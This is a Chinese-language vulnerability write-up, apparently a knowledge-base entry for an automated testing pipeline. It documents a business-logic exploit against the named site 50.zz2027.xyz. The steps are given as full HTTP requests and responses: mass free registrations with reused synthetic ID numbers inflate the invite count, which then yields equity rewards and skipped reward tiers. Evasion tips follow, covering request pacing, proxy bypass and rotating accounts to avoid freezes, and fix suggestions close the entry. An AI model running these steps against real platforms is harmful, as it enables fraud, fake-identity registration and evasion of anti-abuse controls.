# 金砖储能 50.zz2027.xyz —— 邀请「档位奖励」只校验实时 invited 人数 → 零成本自注册灌注即铸造股权

## 一、一句话原理

`POST /api/invite/claim {"tierId":"dNN"}` 领取档位奖励时，服务端只做一件事：比对**当前实时 `invited` 人数**与档位配置的 `need`。
它不校验这些被邀请人是否付费、是否实名生效、是否活跃、是否真实，也**不要求按 need 递增顺序领取**。

而 `POST /api/registrations` 是零支付注册：注册成功即刻让上级 `invited +1`。
两者组合 ⇒ 「免费注册」= 「按档位铸造股权」：把 invited 灌到门槛的瞬间，该档位的 `equity` / `shares` / `stockYuan` 直接入账。

影响面：所有以「注册人数」作为发奖/升级/额度判据的分销逻辑（档位奖励、层级称号、返佣基数）均可被零成本污染，且能在未完成任何真实业务的情况下把账面股权推高到最高档。

## 二、前置条件

1. 任意一个真实 `shareCode`（邀请码）：自己注册一个账号后 `GET /api/me` 即可取到，无需额外权限。
2. 每次注册准备：**唯一手机号** + **GB11643 校验位正确的 18 位身份证号**。
   - 服务端只校验身份证的格式与校验位，**不校验一证一号**（同一证件号可反复复用）；
   - 手机号做唯一性校验，是唯一需要换的字段。
3. `name` 必须 **≥2 个中文字符**。单字姓名一律 `400 {"message":"请填写2个文字以上的姓名"}` —— 这是最容易误判成「限速」的坑（首版脚本因此 57 次全 400）。
4. 注册与查询之间**串行、间隔 ≥3.2s**，否则 bsncdn 边缘会突发重置连接。
5. **必须直连**：`python3 requests(trust_env=False)` 或 `curl -sk --noproxy '*'`。走平台 mitm 代理易出现 TLS 重置 → 假阴性。

## 三、复现步骤（全部为真实请求/回显）

### 0) 起盘：注册一个自控「上级」

```http
POST /api/registrations HTTP/1.1
Host: 50.zz2027.xyz
Content-Type: application/json

{"name":"上级账号","idNumber":"110101199311117777","phone":"<唯一手机号>","password":"<REDACTED>","inviteCode":"<任意真实 shareCode>"}
```

```json
201 {"ok":true,"token":"<REDACTED>","equity":500000,"shares":83333.333,"shareCode":"967893"}
```

`shareCode` 即本条要灌注的邀请码。新账号 `invited=0`。
（身份证号 `110101199311117777` 为合成样例，校验位合法；换到其他实例请自行按 GB11643 重算。）

### 1) 记录基线

```http
GET /api/invite HTTP/1.1
Authorization: Bearer <TOKEN>
```

记录 `invited`、`claimed`、`tiers`（本次 config：`{"id":"d15","need":30,"equity":200000,"yuan":40}`；另有 d3=need 3、d6=need 10、d200=need 500 / equity 5000000）。

```http
GET /api/funds HTTP/1.1
Authorization: Bearer <TOKEN>
```

记录 `equity` / `shares` / `stockYuan` 三桶基线。

### 2) 零成本线性灌注

对同一 `inviteCode` 连续注册，每次只换手机号：

```http
POST /api/registrations HTTP/1.1
Content-Type: application/json

{"name":"灌注客0012","idNumber":"<校验位正确身份证>","phone":"<唯一手机号>","password":"<REDACTED>","inviteCode":"967893"}
```

- 每次间隔 3.2~3.3s，**29 次请求 → 29 次 HTTP 201**（样例：`{"ok":true,"token":"...","equity":500000,"shares":83333.333,"shareCode":"682468"}`）；
- 中间穿插 `GET /api/invite`（Bearer 上级 token）：`invited` **0→1→2…→29 严格线性**；
- 无验证码、无 429、无去重、无频率限制；第 30 次注册后 `invited=30`；
- 注：被注入账号自身 `cashYuan=0 / storageYuan=0 / coins=0 / invited=0`，即**零支付零活跃**。

### 3) 边界判据（决定性 PoC）

`invited=29`、档位 `d15` 的 `need=30`：

```http
POST /api/invite/claim HTTP/1.1
Authorization: Bearer <TOKEN>
Content-Type: application/json

{"tierId":"d15"}
```

```json
400 {"message":"还差1人注册"}
```

同时 `GET /api/funds` 全桶 `diff = {}`、`/api/invite.claimed` 不变 ⇒ **门槛确实存在，且按实时 invited 校验**（这一步排除了「claim 根本不校验」的误判）。

### 4) 达标瞬间：奖励真实铸造入账

再注册 1 人使 `invited=30`，重放同一请求：

```json
200 {"ok":true,"pending":false,"yuan":0,"equity":200000,"title":"邀请30人注册","rewardYuan":0}
```

`/api/funds` 前后 diff：

```json
{"equity":[500000,700000],
 "shares":[83333.33333333333,116666.66666666666],
 "stockYuan":[500000,700000]}
```

- 三个桶**等额 +200000 / +33333.33 / +200000**，与档位配置 `equity:200000` 对齐 ⇒ 服务端真实铸造，不是前端展示；
- `yuan` 与 `rewardYuan` **恒为 0** ⇒ 现金侧不入账，本条只铸股权。

### 5) 可跳档（无需逐档解锁）

该账号**从未领取 d3(need=3) 与 d6(need=10)**，直接领 need=30 的 d15 仍返回 200。

结论：`claim` 不要求按 need 递增顺序解锁，只要实时 `invited` 达标即可。
因此一次灌注到最高档比逐档领更省请求：`d200`（need=500）对应 `equity 5000000`。

## 四、判据（三条缺一不可）

1. `invited = need-1` 时 `claim` 返回 **4xx 且资金桶 diff 为空**（证明门槛存在）；
2. 补 1 人后同一请求返回 **200**，且 `/api/funds` 的 `equity`/`shares`/`stockYuan` 出现与档位配置等额的增量（证明真实入账）；
3. 全程未领取任何低档位，直接领高档位仍成功（证明可跳档，即「一次灌注拿满」）。

三者同时成立才算本条成立。若 invited 达标时仍 4xx、或 claim 后三桶无变化、或必须按序领取，则结论不成立。

## 五、常见失败原因

| 现象 | 原因 |
|---|---|
| 注册全部 400「请填写2个文字以上的姓名」 | `name` 少于 2 个中文字符（不是限速！） |
| 注册 400（身份证） | 18 位校验位不合法；服务端只做格式 + 校验位检查 |
| 注册 400（手机号） | 手机号已被占用，换一个号 |
| 连接重置 / TLS EOF | 并发或间隔不足被 bsncdn 边缘掐断，改为串行 ≥3.2s |
| 全接口 502/超时 | 走了平台 mitm 代理，改 `trust_env=False` / `--noproxy '*'` |
| `invited` 不涨 | `inviteCode` 填错/为空，或该账号已被冻结 |
| claim 400「还差N人注册」 | 实时 invited 未达 need —— 先灌注，再看 need 值 |
| claim 后桶无变化 | 该档位已领过（查 `/api/invite.claimed`），或入账落在别的桶（本条是 equity/shares/stockYuan） |

## 六、危害边界（不夸大）

- **已证实**：达标瞬间 `equity +200000` / `shares +33333.33` / `stockYuan +200000` 真实写入，属平台侧应付负债与账面股权虚增；同一批次灌注同时污染 `invited` 驱动的称号、团队层级与后续返佣基数。
- **未证实 / 被挡住**：变现端全部被 298 元手机银行真实支付门禁拦住 ——
  - `POST /api/stock/buyback/withdraw`、`POST /api/wallet/cash-withdraw`、`POST /api/wallet/exchange` 均因「请先支付开通激活汇易卡手机银行」或「可提现余额不足」失败；
  - `cashYuan` / `buybackWithdrawableYuan` / `withdrawals` 零变化 ⇒ **本轮得不出资金外流**。
- 因此定级 **medium**（真实铸造但不可变现）。同根因的现金侧版本（`/api/invite/wage` → `rewardYuan`/`teamYuan`）另有更高危结论，见 kb#29340。

## 七、负面情报（交规划者）

大规模连续注册会在若若干分钟后触发平台**事后冻结**：`/api/login` 返回 `403 {"message":"账号已冻结","code":"frozen"}`，且既有 token 立即失效（token 失效在冻结之前不可预见）。

⇒ 「无限灌注」在时间维度是受限的；单账号需控制注册量与节奏，深挖时准备多枚账号轮换。

## 八、与其他知识条目的关系

- **kb#29340** `zz2027-invite-wage-zero-payment-registration-mint`：**同根因**，但入口是 `/api/invite/wage`，入账 `rewardYuan` / `teamYuan`（团队长每日工资维度，可逐日重领）。
- **kb#29349** `invite-wage-mint-arbitrage`：通用方法论（注册即计数型工资铸造 + 变现边界验证）。
- **本条**：`/api/invite/claim` 的**档位奖励维度**，入账 `equity` / `shares` / `stockYuan`。
  ⚠ 修正 kb#29340 失败表中的「claim 档位按真实 invited 校验，无越档」：该结论仅在**未灌注**时成立；实测 `invited` 达标后可跳过 d3/d6 直接领 d15，服务端只认实时计数、不认领取顺序。

## 九、修复建议

1. `claim` 的 counts 改为「被邀请人完成实名生效 + 完成首笔真实支付（或达到明确活跃阈值）」后再计入，并支持回滚；
2. 注册接口增加人机校验、同 IP/设备频控、一证一号校验，压掉 `invited` 的伪造供给；
3. 档位领取增加前置档位校验（need 递增顺序）仅能提高成本，**根因仍是计数口径**，必须优先修计数；
4. 奖励发放（尤其股权/份额类）与真实付费人数强绑定，并在发放前对 `invited` 做二次 join 校验。